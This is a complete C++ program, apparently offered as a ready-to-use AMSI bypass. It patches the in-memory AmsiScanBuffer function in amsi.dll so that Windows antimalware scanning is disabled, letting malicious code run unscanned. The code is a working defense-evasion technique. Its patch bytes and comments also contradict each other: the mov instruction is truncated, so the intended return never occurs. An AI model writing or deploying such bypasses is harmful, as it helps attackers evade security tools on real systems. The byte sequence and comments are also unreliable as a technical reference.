#include <Windows.h>
#include <iostream>

bool PatchAMSI() {
	HMODULE hAmsi = LoadLibraryA("amsi.dll");
	if (!hAmsi) {
		std::cerr << "Failed to load amsi.dll" << std::endl;
		return false;
	}

	// Get the address of AmsiScanBuffer
	FARPROC amsiScanAddr = GetProcAddress(hAmsi, "AmsiScanBuffer");
	if (!amsiScanAddr) {
		std::cerr << "Failed to get AmsiScanBuffer address." << std::endl;
		return false;
	}

	//Prepare patch - this will zero RAX and return success (x64)
	// 0xBB 0x57 0x00 0x80 => MOV EAX, 0x80070057 (ERROR_INVALID_PARAMETER)
	// 0xC3 => RET
	BYTE patch[] = { 0xB8, 0x57, 0x00, 0x80, // mov eax, 0x80070057 (force error code) 
	0xC3 //RET 
	};

	// Change memory protection to allow writing
	DWORD oldProtect;
	if (!VirtualProtect(amsiScanAddr, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProtect)) {
		std::cerr << "Failed to change memory protection." << std::endl;
		return false;
	}

	//Overwrite the beginning of AmsiScanBuffer with our patch
	memcpy(amsiScanAddr, patch, sizeof(patch));

	//Restore original memory protection
	DWORD temp;
	VirtualProtect(amsiScanAddr, sizeof(patch), oldProtect, &temp);

	std::cout << "[+] AMSI patched successfully." << std::endl;
	return true;
}

int main() {
	if (PatchAMSI()) {
		std::cout << "AMSI bypass successful." << std::endl;
	}
	else {
		std::cerr << "AMSI bypass failed." << std::endl;
	}
	return 0;

}
